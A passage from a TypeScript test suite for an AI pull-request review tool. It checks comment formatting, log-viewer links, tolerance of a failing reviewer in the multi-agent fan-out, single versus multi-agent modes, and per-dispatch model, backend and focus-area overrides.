      expect(body).toContain("src/g7.ts:7-8");
      expect(body).not.toContain("src/g8.ts");
      expect(body).toContain("_…and 1 more (see check annotations)._");
    }).pipe(Effect.provide(layer));
  });

  it.effect("unknown style value → falls back to default (forward-compat)", () => {
    const { layer, handles } = makeCFRuntimeTest({
      config: { ...backendConfig, "pr-review.style": "future-format" },
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: "diff --git a/x.ts b/x.ts\n+++ b/x.ts\n+x\n" },
      modelGateway: { responses: [emptyReport] },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));
      const body = handles.github.pullReviewCalls[0]!.body;
      // Unknown style → silently parse as default; never fails the review.
      expect(body).toContain("### AI code review");
    }).pipe(Effect.provide(layer));
  });

  // ---- log-viewer link: PR comment deep-links to full logs + reviewed diff ---
  // #137 surfaced a run's produced artifacts (incl. `pr-review.diff`) in the log
  // viewer; this links the PR comment back to it. The URL comes from
  // `io.viewerUrl` (dispatcher-minted, tokened) — `none` on a deploy with no
  // public origin / log-link key, in which case the comment renders link-less.

  const VIEWER_URL = "https://fd.example/logs/exec-1?t=tok";

  it.effect("viewerUrl present → comment footers a `View full logs & reviewed diff` link", () => {
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      io: { viewerUrl: VIEWER_URL },
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: "diff --git a/x.ts b/x.ts\n+++ b/x.ts\n+x\n" },
      modelGateway: { responses: [emptyReport] },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));
      const body = handles.github.pullReviewCalls[0]!.body;
      expect(body).toContain(`📋 [View full logs & reviewed diff ↗](${VIEWER_URL})`);
      // Footer sits above the idempotency marker, not after it.
      expect(body.indexOf(VIEWER_URL)).toBeLessThan(
        body.indexOf("<!-- flare-dispatch: pr-review -->"),
      );
    }).pipe(Effect.provide(layer));
  });

  it.effect("viewerUrl absent → comment renders link-less (historical form)", () => {
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: "diff --git a/x.ts b/x.ts\n+++ b/x.ts\n+x\n" },
      modelGateway: { responses: [emptyReport] },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));
      const body = handles.github.pullReviewCalls[0]!.body;
      expect(body).not.toContain("View full logs");
    }).pipe(Effect.provide(layer));
  });

  it.effect("viewerUrl present → failure comment also links back to the logs", () => {
    // No backend config → `resolve-backend` fails fast, exercising the error
    // boundary's failure-comment path.
    const { layer, handles } = makeCFRuntimeTest({
      io: { viewerUrl: VIEWER_URL },
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: "diff --git a/x.ts b/x.ts\n+++ b/x.ts\n+x\n" },
      modelGateway: { responses: [emptyReport] },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));
      const comment = handles.github.pullReviewCalls[0]!;
      expect(comment.body).toContain("could not complete");
      expect(comment.body).toContain(`📋 [View full logs & reviewed diff ↗](${VIEWER_URL})`);
    }).pipe(Effect.provide(layer));
  });

  // ---- fault-isolated fan-out: one bad reviewer must not sink the review -----
  // The whole point of the multi-agent fan-out is resilience. A single domain
  // whose model call returns unparseable output (the live `StructuredOutputInvalid:
  // empty` failure) or a transient gateway error is dropped to zero findings and
  // flagged in the engagement line — the review still ships with the domains that
  // succeeded. Only when EVERY reviewer fails does the run go red.

  // A diff big enough to classify `lite` (4 domain reviewers) on a NON-lintable
  // path, so `oxlint-scan` short-circuits (no exec/read) and the model fan-out
  // is the only model path under test.
  const liteDiff = [
    "diff --git a/notes/feature.txt b/notes/feature.txt",
    "+++ b/notes/feature.txt",
    ...Array.from({ length: 60 }, (_, i) => `+line ${i}`),
  ].join("\n");

  it.effect("one reviewer's unparseable output is tolerated — the review still completes", () => {
    // json mode so each domain makes exactly one model call. The first response
    // is a schema-mismatch (valid JSON, bad `level`) → that ONE domain fails;
    // the other three return an empty findings object and succeed. Whichever
    // domain grabs the bad response, exactly one errors and the review ships.
    const schemaMismatch = {
      toolCalls: [],
      text: '{"findings":[{"path":"a","startLine":1,"endLine":1,"level":"oops","title":"t","message":"m"}]}',
    } as const;
    const emptyJsonReport = { toolCalls: [], text: '{"findings":[]}' } as const;

    const { layer, handles } = makeCFRuntimeTest({
      config: { ...backendConfig, "pr-review.workers-ai.mode": "json" },
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: liteDiff },
      modelGateway: {
        responses: [schemaMismatch, emptyJsonReport, emptyJsonReport, emptyJsonReport],
      },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));

      // The review COMPLETED — a normal comment, not a "could not complete".
      const body = handles.github.pullReviewCalls[0]!.body;
      expect(body).toContain("### AI code review");
      expect(body).not.toContain("could not complete");
      // Exactly one domain errored — its engagement entry shows `⚠️`.
      expect(body).toMatch(/Reviewers:.*⚠️/);
      // Four domains, one model call each (no schema-mismatch repair retry).
      expect(handles.modelGateway.requests).toHaveLength(4);
    }).pipe(Effect.provide(layer));
  });

  it.effect("EVERY reviewer failing → the run goes red with an honest 'could not complete'", () => {
    // A gateway auth failure on every call → every domain reviewer fails the
    // same way. With nothing to salvage, the run re-raises the cause so the
    // boundary posts a precise failure comment (not a misleading empty review).
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: liteDiff },
      modelGateway: {
        responses: [
          new ModelGatewayError({
            model: "@cf/test/model",
            reason: "auth-failed",
            message: "Workers AI run failed: 401 unauthorized",
          }),
        ],
      },
    });

    return Effect.gen(function* () {
      const exit = yield* Effect.exit(prReview.run(baseInput));
      expect(Exit.isFailure(exit)).toBe(true);

      const comment = handles.github.pullReviewCalls[0]!;
      expect(comment.body).toContain("could not complete");
      // The re-raised typed cause is named precisely in the comment.
      expect(comment.body).toContain("model call failed (auth-failed)");
    }).pipe(Effect.provide(layer));
  });

  // ---- pr-review.agents: single vs multi-agent fan-out -----------------------
  // The collapsed `multi-agent-review` run lives on as `agents: "single"` — one
  // generalist reviewer through the same structured engine. `multi` (default)
  // is the tier-scaled per-domain persona fan-out.

  // A diff big enough to classify `full` (7 personas under multi) — proves the
  // single-mode collapse is the agent COUNT, not a side effect of a small diff.
  const bigFullDiff = [
    "diff --git a/big.ts b/big.ts",
    "+++ b/big.ts",
    ...Array.from({ length: 300 }, (_, i) => `+const pad${i} = ${i};`),
  ].join("\n");

  it.effect(
    'agents:"single" input → ONE generalist reviewer (overrides CONFIG_KV multi + full tier)',
    () => {
      const { layer, handles } = makeCFRuntimeTest({
        // CONFIG_KV says multi; the per-dispatch input must still win.
        config: { ...backendConfig, "pr-review.agents": "multi" },
        sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
        sandboxFiles: { [DIFF_FILE]: bigFullDiff },
        modelGateway: { responses: Array(7).fill(emptyReport) },
      });

      return Effect.gen(function* () {
        yield* Effect.exit(prReview.run({ ...baseInput, agents: "single" }));
        // Exactly one model call despite the full-tier diff + CONFIG_KV multi.
        expect(handles.modelGateway.requests).toHaveLength(1);
        expect(handles.modelGateway.requests[0]!.user).toContain("Review domain: general");
        // The engagement line names the lone generalist reviewer.
        expect(handles.github.pullReviewCalls[0]!.body).toContain("general");
      }).pipe(Effect.provide(layer));
    },
  );

  it.effect("pr-review.agents=single (CONFIG_KV) → one generalist reviewer", () => {
    const { layer, handles } = makeCFRuntimeTest({
      config: { ...backendConfig, "pr-review.agents": "single" },
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: bigFullDiff },
      modelGateway: { responses: Array(7).fill(emptyReport) },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run(baseInput));
      expect(handles.modelGateway.requests).toHaveLength(1);
      expect(handles.modelGateway.requests[0]!.user).toContain("Review domain: general");
    }).pipe(Effect.provide(layer));
  });

  // ---- per-dispatch overrides (the former multi-agent-review use cases) ------

  it.effect("modelId input overrides the resolved backend's model", () => {
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig, // workers-ai.model = "@cf/test/model"
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: "diff --git a/x.ts b/x.ts\n+++ b/x.ts\n+x\n" },
      modelGateway: { responses: Array(7).fill(emptyReport) },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(
        prReview.run({ ...baseInput, agents: "single", modelId: "@cf/bake-off/candidate" }),
      );
      // The bake-off model id rode the dispatch input, not CONFIG_KV.
      expect(handles.modelGateway.requests[0]!.model).toBe("@cf/bake-off/candidate");
    }).pipe(Effect.provide(layer));
  });

  it.effect("backend input overrides the CONFIG_KV backend selection", () => {
    const { layer, handles } = makeCFRuntimeTest({
      // Default backend is workers-ai; seed an anthropic model too so the
      // override resolves. The input must select anthropic.
      config: {
        ...backendConfig,
        "pr-review.anthropic.model": "anthropic/claude-sonnet-4-6",
      },
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: "diff --git a/x.ts b/x.ts\n+++ b/x.ts\n+x\n" },
      modelGateway: { responses: Array(7).fill(emptyReport) },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(prReview.run({ ...baseInput, agents: "single", backend: "anthropic" }));
      expect(handles.modelGateway.requests[0]!.model).toBe("anthropic/claude-sonnet-4-6");
    }).pipe(Effect.provide(layer));
  });

  it.effect("focusArea input is appended to the reviewer system prompt", () => {
    const { layer, handles } = makeCFRuntimeTest({
      config: backendConfig,
      sandboxProgram: { "git diff": { exitCode: 0, stdout: "" } },
      sandboxFiles: { [DIFF_FILE]: "diff --git a/x.ts b/x.ts\n+++ b/x.ts\n+x\n" },
      modelGateway: { responses: Array(7).fill(emptyReport) },
    });

    return Effect.gen(function* () {
      yield* Effect.exit(
        prReview.run({
          ...baseInput,
          agents: "single",
          focusArea: "concurrency safety",
        }),
      );
      expect(handles.modelGateway.requests[0]!.system).toContain(
        "Extra focus for this review: concurrency safety",
      );
    }).pipe(Effect.provide(layer));
  });
});
